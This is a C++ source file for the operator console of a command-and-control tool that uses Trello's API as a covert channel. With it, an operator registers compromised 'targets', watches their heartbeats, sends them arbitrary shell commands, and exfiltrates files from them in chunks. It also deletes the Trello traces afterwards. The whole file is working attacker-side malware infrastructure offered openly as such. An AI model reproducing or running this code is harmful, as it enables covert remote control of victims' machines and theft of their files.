// attacker.cpp — multi-target management console + interactive sessions
// Compile: see build.txt

#define NOMINMAX
#include "config.h"
#include "http_utils.h"
#include "trello_api.h"

#include <windows.h>
#include <string>
#include <iostream>
#include <thread>
#include <chrono>
#include <map>
#include <ctime>
#include <vector>
#include <limits>
#include <cstring>

// ------------------------------------------------------------
// Target model
// ------------------------------------------------------------
struct Target {
    std::string systemName;
    std::string userName;
    std::string pid;
    std::string cmdListId;
    std::string resListId;
    std::string activeStatus;
    std::string lastHeartbeat;
    int pollIntervalSecs = 5;
};

// key = "SystemName|UserName|PID"
std::map<std::string, Target> targets;

// ------------------------------------------------------------
// Registration + discovery
// ------------------------------------------------------------
void NewMachineRegistrations() {
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) {
        std::cout << "[-] Failed to fetch registration cards or list empty.\n";
        return;
    }

    auto cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    auto cardNames = JsonExtractArrayStrings(cardsJson, "name");
    auto cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    for (size_t i = 0; i < cardIds.size(); ++i) {
        // Expected format: SystemName|UserName|PID
        std::string combined = cardNames[i];
        size_t first  = combined.find('|');
        size_t second = combined.find('|', first + 1);
        if (first == std::string::npos || second == std::string::npos) {
            std::cout << "[-] Skipping card with invalid name format: " << combined << std::endl;
            continue;
        }

        std::string sysName  = combined.substr(0, first);
        std::string userName = combined.substr(first + 1, second - first - 1);
        std::string pid      = combined.substr(second + 1);
        std::string targetKey = combined;

        if (targets.find(targetKey) != targets.end()) {
            continue;
        }

        std::string desc = UnescapeJson(cardDescs[i]);
        std::cout << "desc: " << desc << std::endl;

        std::string cmdListId, resListId;
        bool alreadyRegistered = false;

        if (!desc.empty()) {
            auto extractId = [&](const std::string& key) -> std::string {
                std::string search = "\"" + key + "\":\"";
                size_t pos = desc.find(search);
                if (pos == std::string::npos) return "";
                pos += search.length();
                size_t end = desc.find("\"", pos);
                if (end == std::string::npos) return "";
                return desc.substr(pos, end - pos);
            };

            cmdListId = extractId("cmdListId");
            resListId = extractId("resListId");
            std::cout << "cmdListId: " << cmdListId << std::endl;
            std::cout << "resListId: " << resListId << std::endl;
            if (!cmdListId.empty() && !resListId.empty()) {
                alreadyRegistered = true;
            }
        }

        if (alreadyRegistered) {
            std::cout << "[*] Target already registered: " << targetKey << std::endl;
            Target t;
            t.systemName = sysName;
            t.userName   = userName;
            t.pid        = pid;
            t.cmdListId  = cmdListId;
            t.resListId  = resListId;
            targets[targetKey] = t;
            continue;
        }

        std::cout << "[*] New registration from: " << targetKey << std::endl;

        std::string cmdListName = sysName + ":" + userName + ":" + pid + ":Commands";
        std::string resListName = sysName + ":" + userName + ":" + pid + ":Results";
        cmdListId = CreateTrelloList(BOARD_ID, cmdListName);
        resListId = CreateTrelloList(BOARD_ID, resListName);

        if (cmdListId.empty() || resListId.empty()) {
            std::cerr << "[-] Failed to create lists for " << targetKey << ". Skipping.\n";
            continue;
        }

        Target t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = cmdListId;
        t.resListId  = resListId;
        targets[targetKey] = t;

        std::string newDesc = "{\"cmdListId\":\"" + cmdListId + "\",\"resListId\":\"" + resListId + "\"}";
        std::string putPath = "/1/cards/" + cardIds[i] + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + JsonEscape(newDesc) + "\"}";
        std::string putResp = HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[+] Updated card " << cardIds[i]
                  << " description with list IDs. Response: " << putResp << std::endl;
    }
}

void DiscoverExistingTargets() {
    targets.clear();
    std::string boardPath = "/1/boards/" + BOARD_ID + "/lists";
    std::wstring wBoardPath = BuildPath(boardPath);
    std::string listsJson = HttpGet(L"api.trello.com", wBoardPath.c_str());
    if (listsJson.empty()) {
        std::cout << "[-] Failed to fetch board lists.\n";
        return;
    }

    auto ids   = JsonExtractArrayStrings(listsJson, "id");
    auto names = JsonExtractArrayStrings(listsJson, "name");

    std::string statusListPath = "/1/lists/" + STATUS_LIST_ID +
        "/cards?filter=open&fields=name,desc,dateLastActivity";
    std::wstring wStatusListPath = BuildPath(statusListPath);
    std::string statusCardsJson = HttpGet(L"api.trello.com", wStatusListPath.c_str());

    struct TargetStatus {
        std::string status;
        std::string lastHeartbeat;
    };
    std::map<std::string, TargetStatus> statusMap;

    if (!statusCardsJson.empty()) {
        auto statusCardNames = JsonExtractArrayStrings(statusCardsJson, "name");
        auto statusCardDescs = JsonExtractArrayStrings(statusCardsJson, "desc");
        auto statusCardActivities = JsonExtractArrayStrings(statusCardsJson, "dateLastActivity");

        std::vector<time_t> heartbeatTimes(statusCardNames.size(), 0);
        time_t newestHeartbeat = 0;
        for (size_t i = 0; i < statusCardNames.size(); ++i) {
            time_t heartbeatTime = 0;

            // Prefer Trello's last-activity time (when the heartbeat PUT arrived).
            // The desc value is the implant's own clock; a VM that is a few minutes
            // ahead of this machine makes a dead target look still within timeout.
            if (i < statusCardActivities.size() && !statusCardActivities[i].empty()) {
                heartbeatTime = ParseTrelloDate(statusCardActivities[i]);
            }
            if (heartbeatTime == 0 && i < statusCardDescs.size() && !statusCardDescs[i].empty()) {
                try {
                    heartbeatTime = static_cast<time_t>(std::stoll(statusCardDescs[i]));
                } catch (...) {
                    heartbeatTime = 0;
                }
            }
            heartbeatTimes[i] = heartbeatTime;
            if (heartbeatTime > newestHeartbeat) {
                newestHeartbeat = heartbeatTime;
            }
        }

        time_t now = time(nullptr);
        for (size_t i = 0; i < statusCardNames.size(); ++i) {
            time_t heartbeatTime = heartbeatTimes[i];
            TargetStatus ts;
            if (heartbeatTime == 0) {
                ts.status = "Offline";
                ts.lastHeartbeat = "Never";
            } else {
                double ageVsNow = difftime(now, heartbeatTime);
                double ageVsNewest = (newestHeartbeat > 0)
                    ? difftime(newestHeartbeat, heartbeatTime) : 0;
                // Offline if stale vs this machine's clock, or vs a fresher peer
                // (covers attacker clock lagging the VM/Trello).
                if (ageVsNow > HEARTBEAT_TIMEOUT || ageVsNewest > HEARTBEAT_TIMEOUT) {
                    ts.status = "Offline";
                } else {
                    ts.status = "Online";
                }
                ts.lastHeartbeat = FormatUtcTime(heartbeatTime);
            }
            statusMap[statusCardNames[i]] = ts;
        }
    }

    for (size_t i = 0; i < ids.size(); ++i) {
        const std::string& name = names[i];
        size_t pos = name.rfind(":Commands");
        if (pos == std::string::npos || pos == 0) continue;

        std::string baseName = name.substr(0, pos);
        std::string resListName = baseName + ":Results";
        std::string resListId;
        for (size_t j = 0; j < ids.size(); ++j) {
            if (names[j] == resListName) {
                resListId = ids[j];
                break;
            }
        }
        if (resListId.empty()) continue;

        size_t first  = baseName.find(':');
        size_t second = baseName.find(':', first + 1);
        if (first == std::string::npos || second == std::string::npos) continue;

        std::string sysName  = baseName.substr(0, first);
        std::string userName = baseName.substr(first + 1, second - first - 1);
        std::string pid      = baseName.substr(second + 1);
        std::string targetKey = sysName + "|" + userName + "|" + pid;

        auto statusIt = statusMap.find(targetKey);
        if (statusIt == statusMap.end()) continue;

        Target t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = ids[i];
        t.resListId  = resListId;
        t.activeStatus = statusIt->second.status;
        t.lastHeartbeat = statusIt->second.lastHeartbeat;
        targets[targetKey] = t;

        std::cout << "[*] Active target: " << targetKey
                  << " (status: " << t.activeStatus << ")"
                  << " (last heartbeat: " << t.lastHeartbeat << ")\n";
    }

    std::cout << "[*] Total active targets: " << targets.size() << std::endl;
}

// ------------------------------------------------------------
// Delete target (Trello cleanup)
// ------------------------------------------------------------
bool DeleteTarget(const Target& t, const std::string& targetKey) {
    DeleteAllCardsInList(t.cmdListId);
    DeleteAllCardsInList(t.resListId);
    ArchiveList(t.cmdListId);
    ArchiveList(t.resListId);
    DeleteCardByNameInList(STATUS_LIST_ID, targetKey);
    DeleteCardByNameInList(RESULTS_LIST_ID, targetKey);
    return true;
}

std::string WaitForResult(const std::string& resListId, int timeoutSecs = 30) {
    auto start = std::chrono::steady_clock::now();
    while (true) {
        std::string cmd, out;
        if (FetchSingleResultForTarget(resListId, cmd, out)) {
            return out;
        }
        auto now = std::chrono::steady_clock::now();
        if (std::chrono::duration_cast<std::chrono::seconds>(now - start).count() > timeoutSecs)
            return "";
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
}

void RunInteractiveSession(const std::string& targetKey,
                           const std::string& cmdListId,
                           const std::string& resListId,
                           int pollIntervalSecs)
{
    PostCommandToTarget(cmdListId, "!session_start");
    std::string sessionResp = WaitForResult(resListId, pollIntervalSecs * 2 + 10);
    if (sessionResp.empty() ||
        (sessionResp.find("Session started") == std::string::npos &&
         sessionResp.find("already active") == std::string::npos))
    {
        std::cout << "[-] Failed to start session. Response: " << sessionResp << std::endl;
        return;
    } else if (sessionResp.find("already active") != std::string::npos) {
        std::cout << "[+] Session was already active.\n";
    } else {
        std::cout << "[+] " << sessionResp << std::endl;
    }

    FetchAllResultsForTarget(resListId);

    std::cout << "Type commands below. Use 'exit' to quit.\n";
    std::cout << "Use '!download <path>' to fetch a file from the target (max 10 MB).\n";
    std::cout << "Use 'upload <path>' to exfil a file from the target (chunked; auto-saved under downloads\\).\n";
    while (true) {
        std::cout << targetKey << " > ";
        std::string cmd;
        std::getline(std::cin, cmd);
        
        if (cmd.empty()) continue;

        if (cmd.rfind("!set_poll ", 0) == 0) {
            try {
                int secs = std::stoi(cmd.substr(10));
                if (secs >= 1) {
                    pollIntervalSecs = secs;
                    PostCommandToTarget(cmdListId, "!set_poll " + std::to_string(secs));
                }
            } catch (...) {}
        }

        if (cmd == "exit" || cmd == "quit") {
            PostCommandToTarget(cmdListId, "!session_stop");
            std::this_thread::sleep_for(std::chrono::seconds(pollIntervalSecs * 2));
            FetchAllResultsForTarget(resListId);
            break;
        }

        if (cmd.rfind("!download ", 0) == 0) {
            std::string cmdCardId = PostCommandToTarget(cmdListId, cmd);
        
            // Wait for result card with attachment URL
            std::string attachUrl;
            std::string resultCardId;
            bool downloadFailed = false;
            auto deadline = std::chrono::steady_clock::now() + std::chrono::seconds(pollIntervalSecs * 2 + 10);
            while (std::chrono::steady_clock::now() < deadline) {
                std::string listPath = "/1/lists/" + resListId + "/cards?filter=open&attachments=true";
                std::string cardsJson = HttpGet(L"api.trello.com", BuildPath(listPath).c_str());
                auto names = JsonExtractArrayStrings(cardsJson, "name");
                auto descs = JsonExtractArrayStrings(cardsJson, "desc");
                auto cardIds = JsonExtractArrayStrings(cardsJson, "id");
                for (size_t i = 0; i < names.size(); ++i) {
                    std::string desc = UnescapeJson(descs[i]);
                    if (desc.rfind("https://", 0) == 0) {   // see point 2 below
                        attachUrl = desc;
                        resultCardId = cardIds[i];
                        break;
                    }
                    else if (!desc.empty()) {
                        // error response from target (PostResults path)
                        std::cout << "[-] Download failed: " << desc << "\n";
                        // clean up so it doesn't break the next command/session
                        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardIds[i]).c_str());
                        downloadFailed = true;
                        break;
                    }
                }
                if (downloadFailed) break;

                if (!attachUrl.empty()) break;
                std::this_thread::sleep_for(std::chrono::seconds(1));
            }
            
            if (!downloadFailed) {
                if (attachUrl.empty()) {
                    std::cout << "[-] Download timed out.\n";
                    HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cmdCardId).c_str());
                    continue;
                }
            
                std::cout << "\nDownload URL:\n" << attachUrl << "\n\n";
                std::cout << "Download the file, then type 'yes' when finished: ";
                std::string confirm;
                std::getline(std::cin, confirm);
            
                if (confirm == "yes" || confirm == "y") {
                    UpdateCardDesc(cmdCardId, "ACK"); // cmdCardId is the id of the command card
                    std::cout << "[+] Ack sent. Target will delete the command card.\n";
    
                    std::string deletePath = "/1/cards/" + resultCardId;
                    std::wstring wDeletePath = BuildPath(deletePath);
                    HttpDelete(L"api.trello.com", wDeletePath.c_str());
                } else {
                    std::cout << "[!] Not acknowledged. Command card stays until you ACK manually.\n";
                }
            }
            continue;
        }

        if (cmd.rfind("upload ", 0) == 0) {
            std::string cmdCardId = PostCommandToTarget(cmdListId, cmd);

            std::string manifestDesc;
            std::string resultCardId;
            bool uploadFailed = false;
            auto deadline = std::chrono::steady_clock::now() +
                            std::chrono::seconds(pollIntervalSecs * 5 + 20);
            while (std::chrono::steady_clock::now() < deadline) {
                std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
                std::string cardsJson = HttpGet(L"api.trello.com", BuildPath(listPath).c_str());
                auto names = JsonExtractArrayStrings(cardsJson, "name");
                auto descs = JsonExtractArrayStrings(cardsJson, "desc");
                auto cardIds = JsonExtractArrayStrings(cardsJson, "id");
                size_t count = names.size();
                if (descs.size() < count) count = descs.size();
                if (cardIds.size() < count) count = cardIds.size();
                for (size_t i = 0; i < count; ++i) {
                    if (!UploadResultNameMatches(names[i], cmd)) continue;

                    std::string desc = UnescapeJson(descs[i]);
                    if (desc.rfind("TRELLO_FILE_MANIFEST:", 0) == 0) {
                        manifestDesc = desc;
                        resultCardId = cardIds[i];
                        break;
                    }
                    if (!desc.empty()) {
                        std::cout << "[-] Upload failed: " << desc << "\n";
                        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardIds[i]).c_str());
                        uploadFailed = true;
                        break;
                    }
                }
                if (uploadFailed) break;
                if (!manifestDesc.empty()) break;
                std::this_thread::sleep_for(std::chrono::seconds(1));
            }

            if (!uploadFailed) {
                if (manifestDesc.empty()) {
                    std::cout << "[-] Upload timed out.\n";
                    HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cmdCardId).c_str());
                } else {
                    std::cout << "\n[+] Upload complete.\n";
                    std::cout << "Card ID: " << resultCardId << "\n";
                    std::cout << "Manifest: " << manifestDesc << "\n";

                    std::string originalName = JsonExtractString(
                        manifestDesc.substr(std::strlen("TRELLO_FILE_MANIFEST:")),
                        "originalName");
                    if (originalName.empty())
                        originalName = "uploaded_file.bin";

                    CreateDirectoryA("downloads", NULL);
                    std::string localPath = std::string("downloads\\") + originalName;
                    std::cout << "[*] Downloading to " << localPath << "...\n";

                    std::string dlError;
                    if (DownloadCardFile(resultCardId, localPath, dlError)) {
                        std::cout << "[+] Saved: " << localPath << "\n\n";
                    } else {
                        std::cout << "[-] Local download failed: " << dlError << "\n\n";
                    }
                }
            }
            continue;
        }

        PostCommandToTarget(cmdListId, cmd);

        const int maxTries = 5;
        bool gotOutput = false;
        for (int i = 0; i < maxTries; ++i) {
            std::this_thread::sleep_for(std::chrono::seconds(pollIntervalSecs));
            std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
            std::wstring wListPath = BuildPath(listPath);
            std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
            if (!cardsJson.empty()) {
                auto cardIds = JsonExtractArrayStrings(cardsJson, "id");
                if (!cardIds.empty()) {
                    if (FetchAllResultsForTarget(resListId)) {
                        gotOutput = true;
                        break;
                    }
                }
            }
        }

        if (!gotOutput) {
            std::cout << "[!] No response after " << maxTries * pollIntervalSecs << " seconds." << std::endl;
        }
    }
}

// ------------------------------------------------------------
// Entry point
// ------------------------------------------------------------
int main(int argc, char* argv[]) {
    if (argc >= 5 && std::string(argv[1]) == "--interactive") {
        std::string targetKey = argv[2];
        std::string cmdListId = argv[3];
        std::string resListId = argv[4];
        int pollIntervalSecs  = (argc >= 6) ? std::stoi(argv[5]) : 5;
        RunInteractiveSession(targetKey, cmdListId, resListId, pollIntervalSecs);
        return 0;
    }

    while (true) {
        std::cout << "\n--- Available Targets ---\n";

        NewMachineRegistrations();

        std::cout << "Refreshing targets...\n";
        std::this_thread::sleep_for(std::chrono::seconds(10));

        DiscoverExistingTargets();

        if (targets.empty()) {
            std::cout << "[!] No targets found. Exiting...\n";
            exit(1);
        }

        int idx = 1;
        std::vector<std::string> keys;
        for (const auto& pair : targets) {
            const Target& t = pair.second;
            std::cout << "  " << idx << ". " << pair.first
                      << "  [" << t.activeStatus << "] (last: " << t.lastHeartbeat << ")\n";
            keys.push_back(pair.first);
            ++idx;
        }
        std::cout << "  R. Refresh targets\n";
        std::cout << "  D. Delete a target\n";
        std::cout << "  0. Quit\n";
        std::cout << "Select target (1-" << keys.size() << "), R to refresh, D to delete, 0 to quit: ";

        std::string choiceStr;
        std::cin >> choiceStr;

        if (choiceStr == "R" || choiceStr == "r") {
            continue;
        }

        if (choiceStr == "D" || choiceStr == "d") {
            std::cout << "Enter target number to delete (1-" << keys.size() << "): ";
            int delChoice;
            std::cin >> delChoice;
            if (delChoice >= 1 && delChoice <= (int)keys.size()) {
                std::string key = keys[delChoice - 1];
                std::cout << "Delete " << key << "? (yes/no): ";
                std::string confirm;
                std::cin >> confirm;
                if (confirm == "yes") {
                    DeleteTarget(targets[key], key);
                    targets.erase(key);
                    std::cout << "[+] Target deleted.\n";
                }
            }
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        int choice;
        try {
            choice = std::stoi(choiceStr);
        } catch (...) {
            std::cout << "[!] Invalid choice.\n";
            std::cin.clear();
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        if (choice == 0) {
            break;
        }
        if (choice < 1 || choice > (int)keys.size()) {
            std::cout << "[!] Invalid choice.\n";
            std::cin.clear();
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        std::string selectedKey = keys[choice - 1];
        Target& tgt = targets[selectedKey];

        std::string cmdLine = "attacker.exe --interactive \"" + selectedKey + "\" \"" +
                              tgt.cmdListId + "\" \"" + tgt.resListId + "\" " +
                              std::to_string(tgt.pollIntervalSecs);

        std::vector<char> cmdBuffer(cmdLine.begin(), cmdLine.end());
        cmdBuffer.push_back('\0');

        STARTUPINFO si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        if (CreateProcess(NULL, cmdBuffer.data(), NULL, NULL, FALSE,
                          CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            std::cout << "[*] Interactive session started in a new window for "
                      << selectedKey << "\n";
        } else {
            std::cout << "[-] Failed to launch interactive session. Error: "
                      << GetLastError() << "\n";
        }

        std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
    }

    std::cout << "Goodbye.\n";
    return 0;
}
